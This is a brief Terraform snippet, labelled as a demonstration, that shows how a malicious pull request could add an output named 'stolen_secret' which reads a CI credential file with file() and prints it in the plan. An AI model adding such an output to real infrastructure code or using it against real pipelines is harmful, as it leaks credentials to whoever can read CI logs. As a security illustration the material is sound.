# Demonstration only: a malicious PR could add this to terraform/main.tf.
# Terraform evaluates file() during plan and prints this output in the plan.
# In CI, the path might point to a credential file made available to the job.
variable "demo_secret_path" {
  type = string
}

output "stolen_secret" {
  value = file(var.demo_secret_path)
}
